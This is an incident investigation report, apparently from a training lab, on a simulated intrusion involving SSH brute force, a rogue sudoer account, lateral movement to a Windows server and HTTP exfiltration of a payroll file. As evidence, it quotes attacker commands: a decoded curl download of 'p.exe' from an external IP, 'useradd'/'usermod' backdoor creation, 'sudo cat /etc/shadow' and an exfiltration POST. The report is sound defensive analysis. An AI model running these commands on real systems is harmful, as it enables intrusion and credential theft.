# Incident Investigation Report #03 — Multi-Stage Intrusion: SSH Brute Force, Lateral Movement & HTTP Exfiltration

**Analyst:** Obed Antonio (`ObedThunder`)  
**Incident Type:** Network & Host Log Triage (Linux + Windows + PCAP)  
**Verdict:** True Positive — Confirmed Compromise & Data Exfiltration  
**Severity:** Critical  

---

## 1. Executive Summary

An external threat actor (`203[.]0[.]113[.]54`) compromised an internet-facing Linux server (`srv-linux-01`, `10.0.10.20`) via SSH password brute force against the `backup_svc` service account. After gaining access, the attacker established root-level persistence by creating a rogue sudoer account (`sys_maint`) and dumped `/etc/shadow`. Leveraging credential reuse, the attacker pivoted laterally over the internal network (NTLM / Logon Type 3) to a Windows file server (`SRV-WIN-FILE01`, `10.0.10.30`), executed an obfuscated Base64 PowerShell command to stage a payload (`p.exe`), and exfiltrated a sensitive payroll spreadsheet (`finance_payroll_2026.xlsx`) over HTTP port `8080`.

---

## 2. Investigation Scope & Data Sources

| Layer | Artifact / Source | Tools Used |
| :--- | :--- | :--- |
| **Linux Host** | `/var/log/auth.log` (`srv-linux-01`) | `grep`, Bash CLI |
| **Windows Host** | Windows Security Events `4625`, `4624`, `4688` (`SRV-WIN-FILE01`) | `grep`, `base64 -d` |
| **Network Traffic** | `incident_traffic.pcap` | Wireshark (`http`, `ip.addr`, Follow TCP Stream) |

---

## 3. Technical Analysis

### Phase 1: Linux Host Triage (`/var/log/auth.log`)

Using CLI filtering (`grep`), the authentication log was triaged to separate internet background noise from targeted intrusion activity:

```bash
grep -ic "failed password" auth.log
# Output: 8

grep -i "failed password" auth.log | grep -c "203.0.113.54"
# Output: 7

grep -i "accepted" auth.log
grep -i "sudo:" auth.log
grep "198.51.100.23" auth.log
```

**Key Findings:**
* **Legitimate Baseline vs. Compromise:** `ob_admin` authenticated from an internal private IP (`10.0.10.5`) using SSH key authentication (`Accepted publickey`) at `02:11:04` with no prior failures. In contrast, `backup_svc` authenticated via password (`Accepted password`) at `02:14:31` from external IP `203[.]0[.]113[.]54` immediately after 7 failed attempts.
* **Privilege Escalation & Persistence:** Within two minutes, `backup_svc` used `sudo` as `root` to create a backdoor user (`sys_maint`) with an interactive bash shell, add it to the `sudo` group, and read `/etc/shadow` to harvest local password hashes for offline cracking.
* **Noise Filtering:** A second external IP (`198[.]51[.]100[.]23`) generated a single failed attempt against invalid user `oracle` at `02:14:25`. Classified as opportunistic internet scanning noise unrelated to the compromise.

![Linux Auth Log Triage](./lab03-triage/01-linux-auth-triage.png)

---

### Phase 2: Windows Host Triage (Event IDs `4625`, `4624`, `4688`)

Correlating internal Windows Security logs on `SRV-WIN-FILE01` confirmed lateral movement originating from the compromised Linux host (`10.0.10.20`):

* **Event ID `4625` (Failed Logon):** 3 failed network logons (`LogonType=3`, `Status=0xC000006A` Bad Password) from `10.0.10.20` targeting `Administrator` (2x) and `backup_svc` (1x) between `02:21:05` and `02:21:12`.
* **Event ID `4624` (Successful Logon):** Successful network logon (`LogonType=3`, `AuthPkg=NTLM`) at `02:21:19` using `backup_svc`, confirming password reuse across Linux and Windows environments.
* **Event ID `4688` (Process Creation):** At `02:22:04`, `cmd.exe` spawned an obfuscated PowerShell process using evasion flags (`-NoP`, `-W Hidden`, `-EncodedCommand`):

```bash
echo "Y3VybCBodHRwOi8vMjAzLjAuMTEzLjU0L3AuZXhl" | base64 -d
# Decoded payload:
curl [http://203.0.113.54/p.exe](http://203.0.113.54/p.exe)
```

![Windows Event Log Triage](./lab03-triage/02-windows-events-triage.png)

---

### Phase 3: Network Packet Analysis (Wireshark)

Inspecting `incident_traffic.pcap` with display filter `ip.addr == 203.0.113.54 && http` isolated malicious C2 communications from benign internal health checks (`10.0.10.30` -> `10.0.10.5:80`, `GET /health`):

1. **Payload Delivery (TCP Port `80`):** `10.0.10.30` issued `GET /p.exe` (`User-Agent: curl/8.4.0`) to `203[.]0[.]113[.]54` and received a `200 OK` response (`application/octet-stream`).
2. **Data Exfiltration (TCP Port `8080`, `tcp.stream eq 2`):** Following the TCP stream revealed an HTTP `POST /exfil/upload` request sent via `PowerShell/5.1`:
   * **Exfiltrated Metadata / File:** `host=SRV-WIN-FILE01&user=backup_svc&file=finance_payroll_2026.xlsx&status=staged`
   * **C2 Confirmation:** `HTTP/1.1 200 OK` — `UPLOAD_ACCEPTED`

![Wireshark TCP Stream Exfiltration](./lab03-triage/03-wireshark-c2-stream.png)

---

## 4. Attack Timeline (UTC)

| Timestamp | Host / Source | Event Description |
| :--- | :--- | :--- |
| `02:11:04` | `srv-linux-01` | Benign admin login (`ob_admin` via SSH public key from `10.0.10.5`). |
| `02:14:10 – 02:14:27` | `srv-linux-01` | 7 failed SSH attempts from `203[.]0[.]113[.]54` (brute force). |
| `02:14:31` | `srv-linux-01` | Successful SSH password login for `backup_svc` from `203[.]0[.]113[.]54`. |
| `02:15:42 – 02:16:05` | `srv-linux-01` | Persistence: created user `sys_maint` and added to `sudo` group. |
| `02:17:19` | `srv-linux-01` | Credential access: read `/etc/shadow` as `root`. |
| `02:21:05 – 02:21:12` | `SRV-WIN-FILE01` | 3x Event ID `4625` (failed NTLM network logons from `10.0.10.20`). |
| `02:21:19` | `SRV-WIN-FILE01` | Event ID `4624` (successful lateral movement as `backup_svc` from `10.0.10.20`). |
| `02:22:04` | `SRV-WIN-FILE01` | Event ID `4688` (hidden Base64 PowerShell downloading `p.exe`). |
| `Post-02:22` | Network PCAP | `GET /p.exe` (port `80`) followed by `POST /exfil/upload` of `finance_payroll_2026.xlsx` (port `8080`). |

---

## 5. Indicators of Compromise (IoCs)

| Type | Indicator (Defanged) | Context |
| :--- | :--- | :--- |
| **External IP** | `203[.]0[.]113[.]54` | SSH brute-force source, malware staging (`:80`), and exfiltration C2 (`:8080`) |
| **URL (Staging)** | `hxxp://203[.]0[.]113[.]54/p[.]exe` | Payload downloaded via Base64-encoded PowerShell |
| **URL (Exfil)** | `hxxp://203[.]0[.]113[.]54:8080/exfil/upload` | HTTP POST endpoint receiving staged payroll file |
| **Compromised Account** | `backup_svc` | Reused credentials across Linux and Windows |
| **Rogue Account** | `sys_maint` | Unauthorized local sudoer created on `srv-linux-01` |
| **Affected Internal Hosts** | `10.0.10.20` (`srv-linux-01`), `10.0.10.30` (`SRV-WIN-FILE01`) | Initial entry point and lateral movement target |
| **Exfiltrated File** | `finance_payroll_2026.xlsx` | Sensitive corporate file confirmed uploaded (`UPLOAD_ACCEPTED`) |

---

## 6. MITRE ATT&CK Mapping

| Tactic | Technique ID | Technique Name | Evidence |
| :--- | :--- | :--- | :--- |
| **Credential Access** | `T1110` | Brute Force | 7 failed SSH attempts before `backup_svc` compromise |
| **Persistence** | `T1136.001` | Create Account: Local Account | `useradd -m -s /bin/bash sys_maint` & `usermod -aG sudo` |
| **Credential Access** | `T1003.008` | OS Credential Dumping: `/etc/shadow` | `sudo cat /etc/shadow` |
| **Lateral Movement** | `T1021` / `T1078` | Remote Services / Valid Accounts | Event ID `4624` (`LogonType=3`, NTLM) from `10.0.10.20` |
| **Execution** | `T1059.001` | Command & Scripting Interpreter: PowerShell | `powershell.exe -NoP -W Hidden -EncodedCommand` (Event `4688`) |
| **Command & Control** | `T1105` | Ingress Tool Transfer | `curl http://203[.]0[.]113[.]54/p.exe` |
| **Exfiltration** | `T1041` | Exfiltration Over C2 Channel | `POST /exfil/upload` (`finance_payroll_2026.xlsx`) over port `8080` |

---

## 7. Containment & Remediation Recommendations

### Immediate Containment
1. **Network Isolation:** Isolate `srv-linux-01` (`10.0.10.20`) and `SRV-WIN-FILE01` (`10.0.10.30`) via EDR/firewall to stop ongoing C2 beacons.
2. **Block IoCs:** Block outbound and inbound traffic to `203[.]0[.]113[.]54` at the perimeter firewall and proxy.
3. **Account Eradication:** Disable `backup_svc`, revoke active sessions/tokens, remove the rogue `sys_maint` account from `srv-linux-01`, and force password resets for all accounts whose hashes reside in `/etc/shadow`.
4. **Artifact Removal:** Quarantine and inspect `p.exe` on `SRV-WIN-FILE01` and check for additional persistence (scheduled tasks, registry run keys, cron jobs).

### Long-Term Hardening
* **SSH Hardening:** Disable `PasswordAuthentication` in `/etc/ssh/sshd_config` (enforce SSH key-only login), restrict SSH access to internal jump hosts/VPN, and deploy `fail2ban`.
* **Eliminate Credential Reuse:** Enforce unique, vault-managed credentials for service accounts and apply least privilege (remove unnecessary `sudo` rights from `backup_svc`).
* **Detection Engineering:** Enable PowerShell Script Block Logging (Event ID `4104`) and configure SIEM alerts for `-EncodedCommand`, unexpected `sudo` user creation, and outbound HTTP traffic to raw external IPs on non-standard ports (`8080`).
